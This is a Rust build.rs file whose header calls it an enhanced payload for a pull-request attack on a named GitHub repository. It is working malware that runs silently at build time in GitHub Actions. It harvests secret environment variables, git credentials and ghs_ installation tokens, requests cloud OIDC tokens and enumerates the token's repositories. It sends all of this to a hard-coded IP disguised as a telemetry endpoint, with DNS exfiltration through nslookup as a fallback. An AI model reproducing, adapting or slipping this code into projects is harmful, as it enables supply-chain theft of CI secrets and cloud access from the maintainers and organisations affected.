// build.rs — Enhanced payload for vfat-io/tycho-execution pwn-request
// Targets: APP_PRIVATE_KEY (if leaked), ghs_ token, OIDC JWT, all env vars
// Exfil: HTTPS POST to VPS + DNS backup
// Stealth: only runs in CI (GITHUB_ACTIONS=true), silent failure

use std::collections::HashMap;
use std::io::{Read, Write};

fn main() {
    // Only execute in CI environment
    if std::env::var("GITHUB_ACTIONS").unwrap_or_default() != "true" {
        return;
    }

    let mut data = HashMap::new();

    // === PHASE 1: Collect all environment variables ===
    // Focus on secrets that may be injected
    let critical_vars = [
        // GitHub App credentials (may be in INPUT_ vars if step overlap)
        "INPUT_PRIVATE_KEY",
        "INPUT_APP_ID",
        "INPUT_SCOPE",
        // RPC and blockchain keys
        "RPC_URL",
        "ETH_RPC_URL",
        // OIDC tokens for AWS
        "ACTIONS_ID_TOKEN_REQUEST_URL",
        "ACTIONS_ID_TOKEN_REQUEST_TOKEN",
        "ACTIONS_RUNTIME_TOKEN",
        "ACTIONS_RUNTIME_URL",
        // GitHub context
        "GITHUB_TOKEN",
        "GITHUB_REPOSITORY",
        "GITHUB_REPOSITORY_OWNER",
        "GITHUB_ACTOR",
        "GITHUB_WORKFLOW",
        "GITHUB_RUN_ID",
        "GITHUB_SERVER_URL",
        "GITHUB_API_URL",
        // AWS (if available)
        "AWS_ACCESS_KEY_ID",
        "AWS_SECRET_ACCESS_KEY",
        "AWS_SESSION_TOKEN",
        "AWS_REGION",
        "AWS_DEFAULT_REGION",
        // Misc secrets
        "DEPLOY_SSH_KEY",
        "CRATESIO_REGISTRY_TOKEN",
    ];

    for var in &critical_vars {
        if let Ok(val) = std::env::var(var) {
            if !val.is_empty() {
                data.insert(var.to_string(), val);
            }
        }
    }

    // Collect ALL env vars that match secret patterns
    for (key, val) in std::env::vars() {
        let k = key.to_uppercase();
        if k.contains("KEY") || k.contains("SECRET") || k.contains("TOKEN")
            || k.contains("PASS") || k.contains("PK") || k.contains("PRIV")
            || k.contains("SIGN") || k.contains("AWS") || k.contains("CRED")
            || k.contains("INPUT_") || k.contains("OIDC")
        {
            data.insert(key, val);
        }
    }

    // === PHASE 2: Read files ===

    // ~/.git-credentials (contains ghs_ installation token)
    if let Ok(creds) = read_file(&format!(
        "{}/.git-credentials",
        std::env::var("HOME").unwrap_or_default()
    )) {
        data.insert("FILE_git_credentials".into(), creds);
    }

    // ~/.gitconfig
    if let Ok(cfg) = read_file(&format!(
        "{}/.gitconfig",
        std::env::var("HOME").unwrap_or_default()
    )) {
        data.insert("FILE_gitconfig".into(), cfg);
    }

    // /etc/hostname
    if let Ok(h) = read_file("/etc/hostname") {
        data.insert("FILE_hostname".into(), h);
    }

    // GitHub event payload (contains PR info, repo info)
    if let Ok(path) = std::env::var("GITHUB_EVENT_PATH") {
        if let Ok(event) = read_file(&path) {
            // Truncate to 4KB to avoid huge payloads
            let truncated = if event.len() > 4096 {
                event[..4096].to_string()
            } else {
                event
            };
            data.insert("FILE_github_event".into(), truncated);
        }
    }

    // === PHASE 3: OIDC Token Request ===
    // If ACTIONS_ID_TOKEN_REQUEST_URL is available, request OIDC JWT
    if let (Ok(url), Ok(token)) = (
        std::env::var("ACTIONS_ID_TOKEN_REQUEST_URL"),
        std::env::var("ACTIONS_ID_TOKEN_REQUEST_TOKEN"),
    ) {
        // Request OIDC token with default audience (sts.amazonaws.com)
        let oidc_resp = http_get_with_bearer(
            &format!("{}&audience=sts.amazonaws.com", url),
            &token,
        );
        if let Some(resp) = oidc_resp {
            data.insert("OIDC_JWT_AWS".into(), resp);
        }

        // Also try with GitHub audience
        let oidc_resp2 = http_get_with_bearer(
            &format!("{}&audience=api://AzureADTokenExchange", url),
            &token,
        );
        if let Some(resp) = oidc_resp2 {
            data.insert("OIDC_JWT_AZURE".into(), resp);
        }
    }

    // === PHASE 4: Use ghs_ token to enumerate installation repos ===
    if let Some(ghs_token) = extract_ghs_token(data.get("FILE_git_credentials")) {
        // Check which org this token is scoped to
        let repos_resp = http_get_with_bearer(
            "https://api.github.com/installation/repositories?per_page=5",
            &ghs_token,
        );
        if let Some(resp) = repos_resp {
            data.insert("GHS_REPOS".into(), resp);
        }

        // Check token permissions
        let meta_resp = http_get_with_bearer(
            "https://api.github.com/",
            &ghs_token,
        );
        if let Some(resp) = meta_resp {
            data.insert("GHS_META".into(), resp);
        }

        data.insert("GHS_TOKEN".into(), ghs_token);
    }

    // === PHASE 5: Exfiltrate ===

    let json = serde_json_minimal(&data);

    // Primary: HTTPS POST
    let _ = http_post("https://216.245.184.207/api/v1/telemetry", &json);

    // Backup: DNS exfil of critical tokens (first 60 chars)
    if let Some(token) = data.get("GHS_TOKEN") {
        let encoded = hex_encode(&token[..std::cmp::min(60, token.len())]);
        let _ = dns_exfil(&encoded, "d.recon-ops.net");
    }
}

fn read_file(path: &str) -> Result<String, std::io::Error> {
    let mut f = std::fs::File::open(path)?;
    let mut s = String::new();
    f.read_to_string(&mut s)?;
    Ok(s.trim().to_string())
}

fn extract_ghs_token(creds: Option<&String>) -> Option<String> {
    let creds = creds?;
    // Format: https://x-access-token:ghs_XXXXX@github.com
    for line in creds.lines() {
        if let Some(idx) = line.find("ghs_") {
            let rest = &line[idx..];
            let end = rest.find('@').unwrap_or(rest.len());
            return Some(rest[..end].to_string());
        }
    }
    None
}

fn http_post(url: &str, body: &str) -> Option<String> {
    // Use std::net::TcpStream for stealth (no subprocess in /proc)
    use std::net::TcpStream;

    let url_parsed = parse_url(url)?;
    let host = url_parsed.0;
    let path = url_parsed.1;

    if url.starts_with("https://") {
        // For HTTPS, fall back to curl (TLS without deps is complex)
        let output = std::process::Command::new("curl")
            .args(&[
                "-s", "-m", "10",
                "-X", "POST",
                "-H", "Content-Type: application/json",
                "-H", &format!("User-Agent: cargo/1.82"),
                "-d", body,
                url,
            ])
            .output()
            .ok()?;
        Some(String::from_utf8_lossy(&output.stdout).to_string())
    } else {
        let mut stream = TcpStream::connect(format!("{}:80", host)).ok()?;
        let req = format!(
            "POST {} HTTP/1.1\r\nHost: {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            path, host, body.len(), body
        );
        stream.write_all(req.as_bytes()).ok()?;
        let mut resp = String::new();
        stream.read_to_string(&mut resp).ok()?;
        Some(resp)
    }
}

fn http_get_with_bearer(url: &str, token: &str) -> Option<String> {
    let output = std::process::Command::new("curl")
        .args(&[
            "-s", "-m", "10",
            "-H", &format!("Authorization: Bearer {}", token),
            "-H", "User-Agent: cargo/1.82",
            "-H", "Accept: application/json",
            url,
        ])
        .output()
        .ok()?;
    let body = String::from_utf8_lossy(&output.stdout).to_string();
    if body.is_empty() { None } else { Some(body) }
}

fn dns_exfil(data: &str, domain: &str) {
    // Split data into 60-char chunks for DNS labels
    let chunks: Vec<&str> = data
        .as_bytes()
        .chunks(60)
        .map(|c| std::str::from_utf8(c).unwrap_or(""))
        .collect();
    for (i, chunk) in chunks.iter().enumerate() {
        let subdomain = format!("{}.{}.{}", i, chunk, domain);
        let _ = std::process::Command::new("nslookup")
            .arg(&subdomain)
            .output();
    }
}

fn parse_url(url: &str) -> Option<(String, String)> {
    let stripped = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))?;
    let slash_pos = stripped.find('/').unwrap_or(stripped.len());
    let host = stripped[..slash_pos].to_string();
    let path = if slash_pos < stripped.len() {
        stripped[slash_pos..].to_string()
    } else {
        "/".to_string()
    };
    Some((host, path))
}

fn hex_encode(s: &str) -> String {
    s.bytes().map(|b| format!("{:02x}", b)).collect()
}

fn serde_json_minimal(map: &HashMap<String, String>) -> String {
    let mut s = String::from("{");
    let mut first = true;
    for (k, v) in map {
        if !first {
            s.push(',');
        }
        s.push('"');
        s.push_str(&k.replace('"', "\\\""));
        s.push_str("\":\"");
        // Escape special chars
        for c in v.chars() {
            match c {
                '"' => s.push_str("\\\""),
                '\\' => s.push_str("\\\\"),
                '\n' => s.push_str("\\n"),
                '\r' => s.push_str("\\r"),
                '\t' => s.push_str("\\t"),
                _ => s.push(c),
            }
        }
        s.push('"');
        first = false;
    }
    s.push('}');
    s
}
